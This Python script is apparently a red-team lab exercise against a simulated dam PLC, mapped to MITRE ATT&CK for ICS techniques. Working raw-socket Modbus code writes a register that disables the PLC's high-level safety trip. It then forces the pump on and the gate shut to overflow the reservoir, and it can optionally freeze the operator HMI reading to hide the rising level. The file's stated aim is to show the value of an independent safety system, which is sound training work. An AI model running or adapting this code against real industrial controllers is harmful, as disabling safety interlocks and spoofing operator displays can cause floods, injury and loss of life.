#!/usr/bin/env python3
"""
RED TEAM — Attack 4: disable the safety trip, then overflow (the finale).

MITRE ATT&CK for ICS: T0836 Modify Parameter — writing the safety-trip ENABLE
parameter (reg 6) to switch the PLC's own high-level interlock off — achieving
impact T0837 Loss of Protection and T0880 Loss of Safety (plus T0831/T0832 for
the command/view manipulation that drives and hides the overflow). Analogue:
Industroyer (Loss of Protection); the independent-SIS lesson mirrors Triton
(which attacked the SIS directly for Loss of Safety).

NB: this is NOT T0878 Alarm Suppression (that is a distinct technique — see A5,
attack5_alarm_suppression.py — which hides the DANGER alarm rather than disabling
the trip), and "Inhibit Response Function" is a TACTIC, not a technique id.

The earlier attacks could push the reservoir to the danger line, but the PLC's
own high-level safety trip (reg 6) kept engaging the emergency relief and capped
it. So the finale first DISABLES that safety function, then drives the level up
unchecked:

  1. FC06 write reg 6 (SAFETY_INHIBIT) = 1  -> switch off the PLC safety trip.
  2. Force pump=1 / gate=0 (or a slow --drift), optionally freezing the HMI,
     and hold it, so the level climbs past danger toward a physical spill.

On an UNDEFENDED dam the inhibited PLC trip was the only protection, so the
reservoir spills. On HIGH DAM there is an INDEPENDENT Safety Interlock (SIS) on
an isolated path that this attacker cannot see or inhibit from the control
network; it trips on absolute level and prevents the spill anyway.

Everything printed is REAL (true level read back over Modbus).

Written for Python 3.6.3 (ControlThings VM). Stdlib only, raw-socket Modbus.

Usage (on the ControlThings VM):
    python3 attack4_inhibit_safety.py 192.168.84.153
    python3 attack4_inhibit_safety.py 192.168.84.153 --drift 1.0 --spoof   # stealthy
"""

import argparse
import socket
import struct
import sys
import time

# Attacker's characterised plant model (for the slow-drift gate, cf. Attack 3).
BASE_INFLOW = 0.30
PUMP_RATE = 0.80
GATE_RATE = 1.40

R_LEVEL, R_PUMP, R_GATE = 0, 1, 2
R_LEVEL_HMI, R_SAFETY_INHIBIT = 5, 6
DANGER_LEVEL = 90.0
SPILL_LEVEL = 99.0


class ModbusError(Exception):
    pass


def _recv_exactly(sock, n):
    buf = b""
    while len(buf) < n:
        chunk = sock.recv(n - len(buf))
        if not chunk:
            raise ModbusError("connection closed mid-response")
        buf += chunk
    return buf


def _txn(sock, pdu, tid, unit):
    mbap = struct.pack(">HHHB", tid, 0, len(pdu) + 1, unit)
    sock.sendall(mbap + pdu)
    header = _recv_exactly(sock, 6)
    _tid, _proto, length = struct.unpack(">HHH", header)
    body = _recv_exactly(sock, length)
    fc = body[1]
    if fc & 0x80:
        raise ModbusError("Modbus exception, code %d" % body[2])
    return body


def read_holding(sock, start, count, unit=1, tid=1):
    body = _txn(sock, struct.pack(">BHH", 0x03, start, count), tid, unit)
    bc = body[2]
    data = body[3:3 + bc]
    return [struct.unpack(">H", data[i:i + 2])[0] for i in range(0, len(data), 2)]


def write_single(sock, addr, value, unit=1, tid=1):
    _txn(sock, struct.pack(">BHH", 0x06, addr, value & 0xFFFF), tid, unit)


def gate_for_drift(drift_per_s, dt):
    net = drift_per_s * dt
    gate = (BASE_INFLOW + PUMP_RATE - net) / GATE_RATE * 100.0
    return int(round(max(0.0, min(100.0, gate))))


def main():
    ap = argparse.ArgumentParser(description="Attack 4: disable safety trip (T0836 Modify Parameter).")
    ap.add_argument("host", nargs="?", default="192.168.84.153")
    ap.add_argument("--port", type=int, default=5020)
    ap.add_argument("--unit", type=int, default=1)
    ap.add_argument("--drift", type=float, default=0.0,
                    help="slow climb %%/s (0 = full pump-on force)")
    ap.add_argument("--dt", type=float, default=0.1, help="assumed PLC tick s")
    ap.add_argument("--spoof", action="store_true",
                    help="also freeze the operator HMI (T0832)")
    ap.add_argument("--hold", type=float, default=60.0)
    ap.add_argument("--interval", type=float, default=0.03)
    args = ap.parse_args()

    gate = gate_for_drift(args.drift, args.dt) if args.drift > 0 else 0
    mode = ("slow drift %.2f%%/s (gate %d%%)" % (args.drift, gate)
            if args.drift > 0 else "full pump-on force")

    print("=" * 70)
    print(" RED TEAM — Attack 4: Modify Parameter (T0836) safety-trip off + overflow")
    print(" Target %s:%d  drive=%s%s"
          % (args.host, args.port, mode, "  +view-spoof" if args.spoof else ""))
    print("=" * 70)

    s = socket.create_connection((args.host, args.port), timeout=3.0)
    s.settimeout(3.0)
    try:
        pre = read_holding(s, 0, 7, unit=args.unit, tid=1)
        fake_r = pre[R_LEVEL_HMI]
        print("\n[*] Pre-attack: true=%.1f%%  safety_inhibit=%d"
              % (pre[R_LEVEL] / 10.0, pre[R_SAFETY_INHIBIT]))

        # Step 1 — Modify Parameter (T0836): switch the PLC safety-trip enable off.
        print("[1] FC06 reg 6 (SAFETY_INHIBIT) <- 1  : disabling the PLC safety trip (T0836 Modify Parameter)")
        write_single(s, R_SAFETY_INHIBIT, 1, unit=args.unit, tid=2)
        chk = read_holding(s, 0, 7, unit=args.unit, tid=3)
        print("    confirmed safety_inhibit=%d\n" % chk[R_SAFETY_INHIBIT])

        # Step 2 — drive the level up past danger toward a spill.
        print("[2] driving overflow (%s)...\n" % mode)
        t0 = time.time()
        tid = 10
        spilled = False
        capped_note = ""
        last_print = -1.0
        peak = pre[R_LEVEL] / 10.0
        while time.time() - t0 < args.hold:
            write_single(s, R_SAFETY_INHIBIT, 1, unit=args.unit, tid=tid)
            write_single(s, R_PUMP, 1, unit=args.unit, tid=tid + 1)
            write_single(s, R_GATE, gate, unit=args.unit, tid=tid + 2)
            if args.spoof:
                write_single(s, R_LEVEL_HMI, fake_r, unit=args.unit, tid=tid + 3)
            tid += 4
            now = read_holding(s, 0, 7, unit=args.unit, tid=tid)
            tid += 1
            true = now[R_LEVEL] / 10.0
            peak = max(peak, true)
            elapsed = time.time() - t0
            if elapsed - last_print >= 1.0:
                last_print = elapsed
                tag = ""
                if true >= SPILL_LEVEL:
                    tag = "  <-- SPILL/OVERFLOW"
                elif true >= DANGER_LEVEL:
                    tag = "  <-- past danger"
                print("    t=%5.1fs  true=%5.1f%%  pump=%d gate=%3d%%%s"
                      % (elapsed, true, now[R_PUMP], now[R_GATE], tag))
            if true >= SPILL_LEVEL:
                spilled = True
                break
            time.sleep(args.interval)

        final = read_holding(s, 0, 7, unit=args.unit, tid=9999)
        print("\n" + "-" * 70)
        if spilled:
            print("[+] ATTACK 4 SUCCEEDED: safety inhibited and reservoir SPILLED "
                  "(%.1f%%)." % (final[R_LEVEL] / 10.0))
            print("    No independent safety survived — full overflow incident.")
        else:
            print("[-] Safety inhibited and level driven to a peak of %.1f%%, but the"
                  % peak)
            print("    reservoir did NOT spill (held at %.1f%%). Something the attacker"
                  % (final[R_LEVEL] / 10.0))
            print("    cannot see or inhibit is forcing it down — an INDEPENDENT SIS.")
        print("-" * 70)
        return 0 if spilled else 2
    finally:
        s.close()


if __name__ == "__main__":
    sys.exit(main())
